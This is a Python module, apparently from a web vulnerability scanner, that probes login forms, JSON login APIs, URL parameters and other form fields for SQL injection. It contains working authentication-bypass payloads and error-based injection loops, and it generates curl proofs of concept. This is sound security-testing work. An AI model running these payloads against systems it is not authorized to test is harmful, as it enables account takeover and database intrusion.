import requests
import time
import json
from difflib import SequenceMatcher
from typing import List, Dict, Any, Optional
from urllib.parse import urljoin

# Local application imports
from .common.payloads import PAYLOADS
from .common.utils import (
    get_url_params, 
    build_url_with_payload, 
    get_injectable_fields, 
    get_authenticated_session, 
    generate_curl_poc
)

DB_ERROR_INDICATORS = [
    "sql syntax", "mysql", "unclosed quotation", "odbc driver", 
    "invalid input syntax", "you have an error in your sql syntax",
    "ora-009", "microsoft ole db provider for odbc drivers",
    "syntax error at or near"
]

def check_sqli_in_login_form(base_url: str, form_details: Dict[str, Any], verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """Tests for ERROR-BASED SQL Injection specifically in login forms."""
    findings = []
    session = get_authenticated_session(auth)
    action_url = urljoin(base_url, form_details.get("action", ""))
    method = form_details.get("method", "get").lower()

    username_fields = {'username', 'user', 'email', 'login', 'userid', 'user_id'}
    user_field_name = next((inp.get("name") for inp in form_details.get("inputs", []) if inp.get("name", "").lower() in username_fields), None)

    if not user_field_name:
        return []

    for payload in PAYLOADS["sqli_error"]:
        form_data = {}
        for inp in form_details.get("inputs", []):
            if inp.get("name"):
                if inp.get("name") == user_field_name:
                    form_data[inp.get("name")] = payload
                elif inp.get("type") != "submit":
                    form_data[inp.get("name")] = inp.get("value", "testpassword")
        
        try:
            response = session.request(method, action_url, params=form_data if method == 'get' else None, data=form_data if method == 'post' else None, timeout=10, verify=verify_ssl)
            for error in DB_ERROR_INDICATORS:
                if error in response.text.lower():
                    findings.append({
                        "type": "SQL Injection (Login Form - Error)", "severity": "Critical",
                        "url": action_url, "payload": payload,
                        "evidence": f"Injected into field '{user_field_name}' and triggered database error: '{error}'.",
                        "poc": generate_curl_poc(url=action_url, method=method, data=form_data, auth=auth)
                    })
                    return findings
        except requests.RequestException:
            continue
    return findings

def check_sqli_bypass_in_login_form(base_url: str, form_details: Dict[str, Any], verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """Tests for BOOLEAN-BASED SQL Injection in traditional HTML login forms that lead to an auth bypass."""
    findings = []
    session = get_authenticated_session(auth)
    action_url = urljoin(base_url, form_details.get("action", ""))
    method = form_details.get("method", "get").lower()

    username_fields = {'username', 'user', 'email', 'login', 'userid', 'user_id'}
    user_field_name = next((inp.get("name") for inp in form_details.get("inputs", []) if inp.get("name", "").lower() in username_fields), None)
    
    if not user_field_name:
        return []

    bypass_payloads = ["' OR '1'='1' -- ", "' OR 1=1-- ", "' OR 'x'='x' -- "]
    
    for payload in bypass_payloads:
        form_data = {}
        for inp in form_details.get("inputs", []):
            if inp.get("name"):
                if inp.get("name") == user_field_name:
                    form_data[inp.get("name")] = payload
                elif inp.get("type") != "submit":
                    form_data[inp.get("name")] = inp.get("value", "anypassword")

        try:
            response = session.request(method, action_url, params=form_data if method == 'get' else None, data=form_data if method == 'post' else None, timeout=10, verify=verify_ssl, allow_redirects=False)

            is_redirect = response.status_code in [301, 302, 303, 307, 308]
            has_session_cookie = 'Set-Cookie' in response.headers
            redirect_location = response.headers.get("Location", "")
            is_plausible_redirect = "dashboard" in redirect_location or "account" in redirect_location or redirect_location == "/"

            if is_redirect and is_plausible_redirect or has_session_cookie:
                findings.append({
                    "type": "Authentication Bypass (SQL Injection)", "severity": "Critical",
                    "url": action_url, "payload": payload,
                    "evidence": f"Successfully bypassed login with a boolean-based payload. Server responded with status {response.status_code} and redirected to '{redirect_location}'. A new session cookie was likely set.",
                    "poc": generate_curl_poc(url=action_url, method=method, data=form_data, auth=auth)
                })
                return findings
        except requests.RequestException:
            continue
            
    return findings

def check_json_auth_bypass(
    endpoint_details: Dict[str, Any], 
    verify_ssl: bool, 
    auth: Optional[Dict[str, Any]] = None
) -> List[Dict]:
    """
    Tests for boolean-based SQL Injection in JSON login endpoints that lead to an auth bypass.
    This is designed for modern APIs that accept JSON instead of form data.
    """
    findings = []
    session = get_authenticated_session(auth)
    session.headers.update({"Content-Type": "application/json", "Accept": "application/json"})
    
    url = endpoint_details.get("url")
    method = endpoint_details.get("method", "post").lower()
    original_body = endpoint_details.get("json_body", {})

    if not url or not original_body or not isinstance(original_body, dict):
        return []

    username_fields = {'username', 'user', 'email', 'login', 'userid', 'user_id'}
    username_key = next((key for key in original_body if key.lower() in username_fields), None)

    if not username_key:
        return []

    bypass_payloads = ["' OR '1'='1' -- ", "' OR 1=1-- ", "' OR 'x'='x' -- ", "' or 1=1#"]
    
    for payload in bypass_payloads:
        fuzzed_body = json.loads(json.dumps(original_body))
        
        fuzzed_body[username_key] = payload
        for key in fuzzed_body:
            if key != username_key:
                fuzzed_body[key] = "dummy-password"

        try:
            response = session.request(
                method, url, 
                json=fuzzed_body,
                timeout=10, 
                verify=verify_ssl, 
                allow_redirects=False
            )

            has_session_cookie = 'Set-Cookie' in response.headers
            response_text = response.text.lower()
            body_indicates_success = '"token"' in response_text or '"success"' in response_text or 'successful' in response_text

            if response.status_code == 200 and (has_session_cookie or body_indicates_success):
                findings.append({
                    "type": "Authentication Bypass (JSON SQLi)",
                    "severity": "Critical",
                    "url": url,
                    "payload": payload,
                    "evidence": (
                        f"Successfully bypassed login at JSON endpoint. "
                        f"Server responded with status {response.status_code}. "
                        f"A new session cookie was likely set, and the response body indicated success."
                    ),
                    "poc": generate_curl_poc(url=url, method=method, json_data=fuzzed_body, auth=auth)
                })
                return findings
        except requests.RequestException as e:
            print(f"[JSON Auth Bypass] Request failed for {url}: {e}")
            continue
            
    return findings

def check_sql_injection_in_url(url: str, verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """Scans for ERROR-BASED SQL Injection in URL parameters."""
    findings = []
    session = get_authenticated_session(auth)
    params = get_url_params(url)

    for param in params:
        for payload in PAYLOADS["sqli_error"]:
            test_url = build_url_with_payload(url, param, payload)
            try:
                response = session.get(test_url, timeout=5, verify=verify_ssl, allow_redirects=False)
                for error in DB_ERROR_INDICATORS:
                    if error in response.text.lower():
                        findings.append({
                            "type": "SQL Injection (Error-Based)", "severity": "Critical",
                            "url": test_url, "payload": payload,
                            "evidence": f"Detected database error: '{error}'.",
                            "poc": generate_curl_poc(url=test_url, auth=auth)
                        })
                        return findings
            except requests.RequestException:
                continue
    return findings

def check_sqli_in_form(base_url: str, form_details: Dict[str, Any], verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """Tests for ERROR-BASED SQL Injection in generic form fields."""
    findings = []
    session = get_authenticated_session(auth)
    action_url = urljoin(base_url, form_details.get("action", ""))
    method = form_details.get("method", "get").lower()
    injectable_fields = get_injectable_fields(form_details)

    for input_field in injectable_fields:
        input_name = input_field.get("name")
        if not input_name: continue

        for payload in PAYLOADS["sqli_error"]:
            form_data = {}
            for inp in form_details.get("inputs", []):
                if inp.get("name"):
                    if inp.get("name") == input_name:
                        form_data[inp.get("name")] = payload
                    elif inp.get("type") != "submit":
                        form_data[inp.get("name")] = inp.get("value", "test")
            
            try:
                response = session.request(method, action_url, data=form_data if method == 'post' else None, params=form_data if method == 'get' else None, timeout=10, verify=verify_ssl)
                for error in DB_ERROR_INDICATORS:
                    if error in response.text.lower():
                        findings.append({
                            "type": "SQL Injection (Error-Based, Form)", "severity": "Critical",
                            "url": action_url, "payload": payload,
                            "evidence": f"Field '{input_name}' returned database error '{error}'.",
                            "poc": generate_curl_poc(url=action_url, method=method, data=form_data, auth=auth)
                        })
                        return findings
            except requests.RequestException:
                continue
    return findings